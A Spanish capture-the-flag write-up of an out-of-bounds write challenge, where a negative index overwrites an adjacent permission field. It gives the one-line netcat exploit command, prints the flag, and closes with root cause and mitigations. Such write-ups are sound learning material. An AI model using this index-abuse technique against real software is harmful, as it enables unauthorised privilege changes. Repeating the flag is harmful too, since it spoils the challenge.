# TH-004 — Out-of-Bounds Write

## Estado
**Completado.** Bandera obtenida y confirmada por el usuario.

## Objetivo
Modificar una variable de permiso situada inmediatamente antes del arreglo de entradas contables. El programa valida el límite superior del índice, pero no rechaza índices negativos.

## Información del reto
- Técnica: Out-of-Bounds Write (escritura fuera de límites).
- Servicio: `chals.tropicalhunters.com:9005`
- Binario original: `out-of-bounds`
- SHA-1 del blob de GitHub: `d1372142d524919c82a926aaa82477d18e4d972b`
- Tamaño: 16.232 bytes.
- Arquitectura: ELF 64-bit, x86-64.

## Análisis
La entrada solicita dos enteros: índice y valor. La validación detecta índices por encima del límite permitido, pero no aplica una comprobación equivalente para valores negativos. Por la disposición de los datos en memoria, el índice `-1` alcanza el campo de permiso que precede al arreglo.

El valor decimal `1337` (`0x539`) activa la condición del permiso especial.

## Explotación

Ejecutar desde Termux:

```bash
printf '%s\\n' '-1 1337' | nc chals.tropicalhunters.com 9005
```

### Parámetros utilizados

| Campo | Valor |
|---|---:|
| Índice | `-1` |
| Valor escrito | `1337` |
| Puerto | `9005` |

## Bandera

```text
TH{FCvLQLjjRhkTlGUeehqRp8bm}
```

## Evidencia
El usuario ejecutó el comando contra el servicio del reto y reportó la bandera anterior como resultado.

## Causa raíz
La validación incompleta del índice permite una escritura fuera del arreglo. La operación termina modificando un campo de control adyacente en memoria.

## Mitigaciones
- Validar ambos límites del índice: `index >= 0` y `index < count`.
- Preferir tipos y APIs que permitan comprobar los límites antes de acceder al arreglo.
- Evitar que datos de entrada controlen directamente escrituras sobre campos de autorización.
- Compilar con protecciones y sanitizadores apropiados durante pruebas, como AddressSanitizer y UndefinedBehaviorSanitizer cuando corresponda.

## Aprendizajes
- Los índices negativos también deben validarse.
- La disposición de variables en memoria puede convertir un error de límites en una modificación de estado sensible.
- La evidencia de explotación debe vincularse al binario exacto y al resultado observado.

---
**Repositorio:** [CiberTermux](https://github.com/carlosarauz578-source/CiberTermux)
